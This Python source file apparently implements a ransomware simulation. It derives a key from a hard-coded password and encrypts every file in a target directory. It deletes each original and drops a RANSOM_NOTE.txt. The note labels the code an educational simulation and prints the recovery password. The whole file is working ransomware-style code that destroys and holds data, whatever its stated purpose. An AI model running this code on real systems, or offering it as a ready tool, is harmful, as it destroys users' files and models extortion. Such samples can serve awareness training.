import os
from cryptography.fernet import Fernet
from utils import log, derive_key

PASSWORD = "mysecretkey123"

def encrypt_directory(directory):
    encrypted_files = []
    key = derive_key(PASSWORD)
    fernet = Fernet(key)

    for file in os.listdir(directory):
        path = os.path.join(directory, file)

        if os.path.isfile(path) and not file.endswith(".encrypted"):
            try:
                with open(path, "rb") as f:
                    data = f.read()

                encrypted = fernet.encrypt(data)

                with open(path + ".encrypted", "wb") as f:
                    f.write(encrypted)

                os.remove(path)
                encrypted_files.append(file)
                log(f"Encrypted: {file}")

            except Exception as e:
                log(f"Encryption failed for {file}: {e}")

    create_ransom_note(directory)
    return encrypted_files

def create_ransom_note(directory):
    note = """
⚠️ YOUR FILES HAVE BEEN ENCRYPTED ⚠️

This is an EDUCATIONAL SIMULATION ONLY.

To recover your files:
1. Run the recovery option
2. Enter password: mysecretkey123

Purpose:
• Cybersecurity awareness
• Ethical hacking demonstration
• No malicious intent

Always keep backups!
"""
    path = os.path.join(directory, "RANSOM_NOTE.txt")
    with open(path, "w", encoding="utf-8") as f:
        f.write(note)


    log("Ransom note created")
